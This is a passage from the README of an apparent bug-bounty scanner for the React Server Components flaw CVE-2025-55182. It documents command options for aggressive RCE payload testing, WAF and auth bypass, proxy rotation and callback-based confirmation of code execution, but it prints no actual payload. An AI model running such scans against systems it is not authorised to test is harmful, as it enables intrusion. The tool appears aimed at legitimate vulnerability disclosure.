The `reproduction_steps` field in results JSON contains a complete analyst guide:

1. **Vulnerability explanation** - CVE-2025-55182, affected versions
2. **Manual verification process** - Step-by-step instructions for program to reproduce
3. **Callback setup** - webhook.site instructions
4. **Request details** - headers, payload, expected result
5. **Curl command** - ready to copy/paste
6. **Verification checklist** - What to look for to confirm exploitation
7. **Impact statement** - CVSS 10.0, attack scenarios
8. **Remediation** - upgrade instructions

**Note:** The `proxy_ip` field in `request_details` captures the exit node IP that was used to initiate the payload. This is included for your tracking purposes but is not part of the reproduction steps (which are for the bug bounty program to reproduce on their own infrastructure).

#### Evidence to Collect

1. Screenshot of RCE confirmation output
2. Screenshot of webhook.site showing callback
3. The curl command from results
4. Response headers (especially `X-Action-Redirect`)

---

## Troubleshooting

### "PROXY not set" error
```bash
export PROXY="http://user:pass@p.webshare.io:80"
# Don't use sudo - it doesn't preserve env vars
```

### SSL/Certificate errors
```bash
# For internal domains with custom CA
./fast_scan.sh domains.txt name --ca-cert /path/to/ca.pem
```

### Scan running slow
```bash
# Reduce threads
./fast_scan.sh domains.txt name -t 20

# Skip CVE correlation
./fast_scan.sh domains.txt name --no-correlate
```

### RCE not confirming but indicators found
- Target may have patched version
- WAF may be blocking (try manually with WAF bypass)
- Verify callback URL is set correctly if using callback verification

---

## Command Reference

### fast_scan.sh

```
Usage: ./fast_scan.sh DOMAINS_FILE OUTPUT_PREFIX [OPTIONS]
       ./fast_scan.sh OUTPUT_PREFIX --use-react FILE -o SCAN_FOLDER [OPTIONS]

Options:
  -p, --proxy URL       Proxy URL (PROXY env var has priority if both are set)
  -t, --threads N       Number of threads (default: 50)
  -o, --output DIR      Output directory
  -d, --depth N         Subdomain depth (1-5)
  -l, --log             Enable logging
  --ca-cert FILE        Custom CA certificate
  --no-correlate        Disable CVE correlation

Aggressive Mode Options (all enabled by default):
  --callback URL        Webhook for RCE verification (or set CALLBACK_URL env var)
  --safe-mode           Disable ALL active testing (indicator-only scan)
  --no-payload-test     Disable RCE payload testing only
  --no-waf-bypass       Disable WAF bypass attempts only
  --no-correlate        Disable CVE correlation (enabled by default)

Cache Options:
  --use-react [FILE]    Skip discovery, use cached React endpoints
  --use-subs [FILE]     Skip subfinder, use cached subdomains
```

### Advanced: Direct Modular CLI Usage

**When to use the CLI vs `./fast_scan.sh`:**

| Use Case | Tool | Why |
|----------|------|-----|
| **Full attack surface scan** (subdomain discovery → tech detection → scanning) | `./fast_scan.sh` | Handles the complete pipeline |
| **Re-scan with cached files** | `./fast_scan.sh --use-react` | Use cached React endpoints from previous scan |
| **You already have target URLs** (no discovery needed) | `python -m src.scan` | Skip subfinder/httpx, scan directly |
| **Quick single target test** | `python -m src.scan -u URL` | Fast, no setup needed |
| **Integration into other tools** | `python -m src.scan` | Easy to call from scripts/CI/CD |
| **Programmatic usage** | Import `ReactScanner` class | Use as a Python library |
| **Custom workflows** | `python -m src.scan` | Full control over options |

**Key difference:**
- `./fast_scan.sh` = **Full pipeline** (subfinder → httpx → scanner → CVE correlation → reports)
- `./fast_scan.sh --use-react` = **Re-scan** (uses cached React endpoints, skips discovery)
- `python -m src.scan` = **Just the scanner** (scans targets you provide, no discovery, no CVE correlation, no reports)

**When to use `python -m src.scan` (direct scanner):**
- ✅ You already have a list of React/Next.js URLs to scan (from another tool)
- ✅ You want to scan specific targets without running discovery
- ✅ Quick single target testing
- ✅ Integration into your own scripts/tools/CI/CD
- ✅ Programmatic usage in Python

**When to use `./fast_scan.sh --use-react` (re-scan with cached files):**
- ✅ Re-scanning targets from a previous full scan
- ✅ Using cached React endpoints from `{program}_react.txt`
- ✅ Want the full pipeline (CVE correlation + reports) but skip discovery
- ✅ Testing different scan modes on same targets

**Important:** `--use-react` and `--use-subs` are options for `./fast_scan.sh`, NOT for `python -m src.scan`. The direct scanner doesn't have discovery features - it only scans targets you provide.

**Example use cases for direct scanner:**
```bash
# You already have targets from another tool
# Note: If PROXY env var is set, it will be used automatically (no need for --proxy)
cat my_targets.txt | python -m src.scan -f /dev/stdin

# Quick single target test
# Note: PROXY and CALLBACK_URL env vars are used automatically if set
python -m src.scan -u https://target.com

# Integration into your own script
python -m src.scan -f targets.txt -o results.json && python my_custom_processor.py results.json
```

The scanner has been refactored into a modular architecture. You can use the direct scanner:

```bash
# Basic usage - scan targets you already have
python -m src.scan -f TARGETS [OPTIONS]

# Single target (PROXY and CALLBACK_URL env vars used automatically if set)
python -m src.scan -u https://target.com

# File-based scan with all options
# Note: PROXY and CALLBACK_URL env vars have priority over --proxy/--callback flags
python -m src.scan -f targets.txt \
    -o results.json \
    -v \
    -t 10 \
    --timeout 20

# Safe mode (indicator-only, no RCE)
python -m src.scan -f targets.txt --safe-mode

# Generate reports (separate command)
python -m src.reporting.cli -i results.json -o reports/ --confidence medium

# Generate AI-enhanced reports (requires ANTHROPIC_API_KEY)
python -m src.reporting.cli -i results.json -o reports/ --ai
```

**Full Command Reference:**
```
Required:
  -f, --file FILE       Target URLs file (or use -u for single URL)

Options:
  --proxy URL           Proxy URL (PROXY env var has priority if both are set)
  -o, --output FILE      Output JSON file
  -v, --verbose         Verbose output
  -t, --threads N       Threads (default: 5)
  --timeout N           Timeout seconds (default: 20)
  --delay FLOAT         Base delay between requests (default: 1.0)
  --no-random-delay     Disable random delay variation

Security:
  --verify-ssl          Enable SSL certificate verification
  --ca-cert PATH        Path to custom CA certificate bundle
  --skip-internal       Skip internal domains (default: enabled)

Aggressive Mode (default ON):
  --callback URL        Webhook for RCE verification (or CALLBACK_URL env)
  --safe-mode           Disable all active testing
  --no-payload-test     Disable RCE payloads only
  --no-waf-bypass       Disable WAF bypass only
  --no-cve-correlation  Disable CVE correlation

CVE Correlation:
  --nvd-api-key KEY     NVD API key (or NVD_API_KEY env var)

Other:
  --researcher HANDLE   Bug bounty handle for X-Bug-Bounty-Handle header
  --log-file PATH       Log all output to file
```

### Report Generation CLI

Generate bug bounty reports from scan results:

```bash
python -m src.reporting.cli -i results.json -o reports/ [OPTIONS]
```

**Options:**
```
Required:
  -i, --input FILE      Input JSON file from scanner

Options:
  -o, --output-dir DIR  Output directory for reports (default: reports/)
  --confidence LEVEL    Minimum confidence level: high, medium, low, all (default: high)

AI-Enhanced Reports:
  --ai                  Enable AI-enhanced report generation
  --api-key KEY         Anthropic API key (or set ANTHROPIC_API_KEY env var)

Environment Variables:
  ANTHROPIC_API_KEY     Anthropic API key for AI-enhanced reports
```

**Examples:**
```bash
# Static reports (no API key needed)
python -m src.reporting.cli -i results.json -o reports/

# AI-enhanced reports
export ANTHROPIC_API_KEY="sk-ant-api03-..."
python -m src.reporting.cli -i results.json -o reports/ --ai

# AI reports with explicit key
python -m src.reporting.cli -i results.json -o reports/ --ai --api-key "sk-ant-..."

# Only high confidence findings
python -m src.reporting.cli -i results.json -o reports/ --confidence high --ai
```

**Note:** The shell scripts (`./fast_scan.sh` and `./scan_program.sh`) internally use the new modular CLI (`python -m src.scan`). All functionality has been migrated to the modular architecture.

---

## Important Notes

- **Automatic Environment Variable Usage**:
  - If `PROXY` is set as an environment variable, it will be used **automatically with highest priority** (even over `--proxy` command-line arguments). This allows you to set a default proxy globally.
  - If `CALLBACK_URL` is set as an environment variable, aggressive mode will automatically use it for RCE verification. No need to specify `--callback` unless you want to override it.
  - If `NVD_API_KEY` is set as an environment variable, it will be used automatically for enhanced CVE lookups.
  - If `ANTHROPIC_API_KEY` is set as an environment variable, it will be available for AI-enhanced report generation (use `--ai` flag with reporting CLI).
- **Screen Sessions**: Always use screen for long scans - detach (Ctrl+A, then D) so scans continue even if your SSH connection drops.
- **Ethical Use**: The goal is to prove the vulnerability exists safely. Math calculations (41*271=11111) and callback verification are sufficient evidence. Never cause actual harm.

---

## References

- [React Security Advisory](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [CVE-2025-55182](https://nvd.nist.gov/vuln/detail/CVE-2025-55182)
- [Assetnote Scanner](https://github.com/assetnote/react2shell-scanner)
- [lachlan2k POCs](https://github.com/lachlan2k/React2Shell-CVE-2025-55182-original-poc)

---

## Project Structure

The codebase has been refactored into a modular structure for better maintainability:

```
React2Shell/
├── src/                          # Source code
│   ├── __init__.py
│   ├── scan.py                   # Main scanner CLI entry point
│   ├── utils/                    # Shared utilities (6 modules)
│   │   ├── config.py            # Configuration management
│   │   ├── logger.py             # Tee-style logging
│   │   ├── validators.py         # Input validation
│   │   ├── network.py            # Network utilities
│   │   ├── cache.py              # Response caching
│   │   └── trackers.py           # Dead host tracking
│   ├── scanner/                  # Core scanning logic (10 modules)
│   │   ├── constants.py          # Scanner constants
│   │   ├── payloads.py           # RCE payload generation
│   │   ├── os_fingerprint.py     # OS detection
│   │   ├── proxy_manager.py     # Proxy rotation
│   │   ├── waf_detector.py       # WAF detection
│   │   ├── waf_bypasses.py       # Vendor-specific WAF bypasses
│   │   ├── auth_bypass.py        # Auth bypass attempts
│   │   ├── client.py             # HTTP client
│   │   ├── detector.py           # Vulnerability detection
│   │   └── scanner.py            # Main ReactScanner class
│   ├── cve/                      # CVE correlation (3 modules)
│   │   ├── database.py           # Local CVE database
│   │   ├── nvd_client.py         # NVD API client
│   │   └── correlator.py         # CVE correlator
│   ├── reporting/                # Report generation (4 modules)
│   │   ├── generator.py          # Report generation
│   │   ├── ai_enhancer.py        # AI-enhanced reports (Claude API)
│   │   ├── analyzer.py           # Result analysis
│   │   └── cli.py                # Report CLI
│   └── discovery/                # Placeholder for future work
├── tests/                        # Test suite
│   ├── unit/                     # Unit tests
│   ├── integration/              # Integration tests
│   └── fixtures/                 # Test fixtures and mock data
├── scripts/                       # Shell scripts
│   ├── fast_scan.sh              # Fast scan wrapper
│   └── scan_program.sh           # Full scan program
├── docs/                         # Documentation
├── .env.example                  # Environment variables template
├── requirements.txt              # Python dependencies
├── requirements-dev.txt          # Development dependencies
├── pyproject.toml                # Python package configuration
├── pytest.ini                    # Pytest configuration
├── LICENSE                       # MIT License
└── README.md                     # This file
```

**Key Benefits:**
- ✅ **Modular Design**: Each component has a single responsibility
- ✅ **Easy Testing**: Modules can be tested independently (organized in `tests/` directory)
- ✅ **Better Maintainability**: Changes are isolated to specific modules
- ✅ **Type Safety**: Full type hints throughout
- ✅ **Documentation**: Comprehensive docstrings and structure docs
- ✅ **Package Ready**: `pyproject.toml` for modern Python packaging
- ✅ **Test Configuration**: `pytest.ini` for standardized testing

## License

See LICENSE file for details.

---

**Remember:** The goal is to prove the vulnerability exists safely. Math calculations (41*271=11111) and callback verification are sufficient evidence. Never cause actual harm.
